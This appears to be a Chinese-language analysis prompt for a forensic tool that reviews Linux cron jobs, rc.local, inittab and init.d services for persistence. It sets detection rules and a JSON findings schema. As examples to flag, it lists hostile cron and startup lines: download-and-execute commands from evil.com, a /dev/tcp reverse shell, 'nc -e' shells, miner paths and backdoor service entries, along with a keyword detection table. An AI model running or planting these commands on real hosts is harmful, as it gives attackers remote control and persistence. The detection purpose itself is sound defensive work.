# Autorun 模块分析 Prompt

## 输入文件

### 定时任务
- `autorun/etc/crontab` - 系统定时任务配置
- `autorun/etc/cron.d/*` - 系统级定时任务
- `autorun/etc/cron.daily/*` - 每日任务
- `autorun/etc/cron.hourly/*` - 每小时任务
- `autorun/etc/cron.monthly/*` - 每月任务
- `autorun/etc/cron.weekly/*` - 每周任务
- `autorun/etc/cron.deny` - 禁止使用 cron 的用户
- `autorun/var/log/cron` - cron 执行日志

### 启动脚本
- `autorun/etc/rc.local` - 本地启动脚本
- `autorun/etc/rc.d/rc.local` - rc.local 副本
- `autorun/etc/inittab` - init 配置

### 服务
- `autorun/etc/init.d/*` - SysV init 脚本
- `autorun/etc/rc.d/init.d/*` - init 脚本
- `autorun/etc/rc[0-6].d/*` - 运行级别脚本
- `autorun/etc/rc.d/rc[0-6].d/*` - 运行级别脚本链接

## 分析目标

识别持久化机制、可疑的定时任务、启动项异常。

## 检测要点

### 1. 定时任务 - 可疑命令

**高危模式**:

```bash
# 远程下载执行
curl http://* | bash
wget http://* -O - | sh
curl -s http://* | bash
*/1 * * * * curl http://evil.com/update.sh | bash

# 反弹 shell
* * * * * bash -i >& /dev/tcp/10.0.0.1/4444 0>&1
*/5 * * * * nc -e /bin/sh 10.0.0.1 4444

# 挖矿
0 * * * * /tmp/.hidden/xmrig
*/30 * * * * /dev/shm/miner

# 执行隐藏文件
@reboot /tmp/.script/start
* * * * * /dev/shm/.cache/update
```

**检测关键词**:

| 关键词 | 风险等级 |
|--------|----------|
| `curl \| bash` | critical |
| `wget \| sh` | critical |
| `/dev/tcp/` | critical |
| `bash -i` | critical |
| `nc -e` | critical |
| `/tmp/` | high |
| `/dev/shm/` | high |
| `.hidden` | high |
| `xmrig` | critical |
| `miner` | high |

**严重性**: critical-high
**置信度基准**: 8-10

---

### 2. 定时任务 - 可疑频率

**可疑执行频率**:

```bash
# 每分钟执行
* * * * *

# 高频执行
*/1 * * * *
*/2 * * * *
*/5 * * * *
```

**判断要点**:
- 是否有业务需求
- 执行的命令是否合理
- 是否为恶意软件心跳

**严重性**: medium
**置信度基准**: 5-7

---

### 3. 定时任务 - 可疑位置

**可疑文件位置**:

```bash
/tmp/
/dev/shm/
/var/tmp/
/root/.hidden/
/home/*/.cache/
```

**检测要点**:
- 从非标准位置执行的脚本
- 隐藏目录中的脚本
- 内存中的脚本

**严重性**: high
**置信度基准**: 7-9

---

### 4. cron.deny 异常

**检测要点**:

```bash
# 文件为空 = 允许所有用户使用 cron
# 正常情况应该包含:
daemon
bin
sys
nobody
```

**风险**:
- 被清空以允许恶意用户创建定时任务
- 允许低权限用户持久化

**严重性**: medium
**置信度基准**: 6-8

---

### 5. rc.local 可疑内容

**高危模式**:

```bash
#!/bin/bash
# 正常内容
touch /var/lock/subsys/local

# 可疑内容
nohup /tmp/.backdoor &
/dev/shm/proxy start
curl http://evil.com/shell.sh | bash
iptables -F  # 清空防火墙
```

**检测要点**:
- 非标准的启动命令
- 执行临时目录文件
- 网络相关命令
- 防火墙修改

**严重性**: high
**置信度基准**: 7-9

---

### 6. inittab 异常

**检测要点**:

```bash
# 可疑配置
# 在特定运行级别执行恶意程序
1:2345:respawn:/tmp/.backdoor

# getty 被替换
1:2345:respawn:/sbin/mingetty tty1
# 替换为
1:2345:respawn:/tmp/fake_getty tty1
```

**严重性**: high
**置信度基准**: 8-10

---

### 7. init.d 可疑服务

**检测要点**:

```bash
# 可疑服务名
backdoor
remote
agent
update
crondd  # 伪装 cron
systemdd  # 伪装 systemd

# 服务内容可疑
# 启动隐藏程序
# 下载恶意脚本
# 修改防火墙
```

**正常服务参考**:
```
network
sshd
crond
rsyslog
iptables
```

**严重性**: high
**置信度基准**: 7-9

---

### 8. 运行级别脚本异常

**检测要点**:

```bash
# 新增的可疑链接
S99backdoor -> /etc/rc.d/init.d/backdoor
S01evil -> /tmp/start.sh

# 非标准命名
S[0-9][0-9][a-zA-Z]+
```

**命名规则**:
- `K##name` - Kill (停止)
- `S##name` - Start (启动)
- ## 为两位数字优先级

**严重性**: high
**置信度基准**: 7-9

---

### 9. cron 日志分析

**从 var/log/cron 分析**:

```
# 可疑日志
Mar  1 03:15:01 localhost CROND[72300]: (root) CMD (/tmp/.update)
Mar  1 03:15:01 localhost CROND[72300]: (root) CMD (curl http://evil.com/sh.sh | bash)

# 检测要点
- 执行了哪些命令
- 执行频率
- 执行用户
```

**严重性**: medium-high
**置信度基准**: 6-8

---

### 10. @reboot 任务

**检测要点**:

```bash
# 系统启动时执行
@reboot user /path/to/script
@reboot root /tmp/.start
@reboot nobody /dev/shm/agent
```

**判断**:
- 脚本路径是否合理
- 执行用户是否合理
- 脚本内容是否可疑

**严重性**: medium-high
**置信度基准**: 6-8

---

## 输出结构

```json
{
  "status": "analyzed",
  "stats": {
    "crontab_entries": 数字,
    "cron_d_files": 数字,
    "cron_hourly_files": 数字,
    "cron_daily_files": 数字,
    "init_d_services": 数字,
    "suspicious_count": 数字
  },
  "findings": [
    {
      "id": "AUTO-001",
      "type": "malicious_cron|suspicious_cron|suspicious_rclocal|suspicious_service|...",
      "severity": "critical|high|medium|low|info",
      "confidence": 1-10,
      "title": "简短标题",
      "description": "详细描述",
      "evidence": {
        "file": "文件路径",
        "line": "行内容",
        "schedule": "执行计划（如果是cron）",
        "user": "执行用户",
        "command": "完整命令"
      },
      "mitre_attack": ["T1053.003"],
      "recommendation": "处置建议"
    }
  ]
}
```

---

## 分析步骤

1. **解析 crontab**
   - 提取所有定时任务
   - 分析执行计划
   - 检查命令内容

2. **解析 cron.d/**
   - 列出所有文件
   - 分析每个文件内容
   - 检测非标准文件

3. **解析 cron.hourly/daily/weekly/monthly/**
   - 检查每个脚本
   - 识别可疑内容

4. **解析 rc.local**
   - 检查非标准命令
   - 检测可疑执行

5. **解析 init.d/**
   - 列出所有服务
   - 识别可疑服务
   - 检查服务内容

6. **分析 cron 日志**
   - 提取执行记录
   - 关联可疑任务

---

## 排除规则

### 正常的 cron 任务

```bash
# 系统标准任务
run-parts /etc/cron.hourly
run-parts /etc/cron.daily
/usr/sbin/logrotate
/etc/cron.daily/logrotate
/etc/cron.daily/man-db.cron
/etc/cron.hourly/0anacron
```

### 正常的 rc.local

```bash
#!/bin/bash
touch /var/lock/subsys/local
echo 511 > /proc/sys/net/core/somaxconn
echo never > /sys/kernel/mm/transparent_hugepage/enabled
```

---

## 注意事项

1. 业务定时任务需要与恶意任务区分
2. 考虑服务器角色和业务需求
3. 某些合法工具可能使用高频 cron
4. 需结合进程模块验证任务是否执行
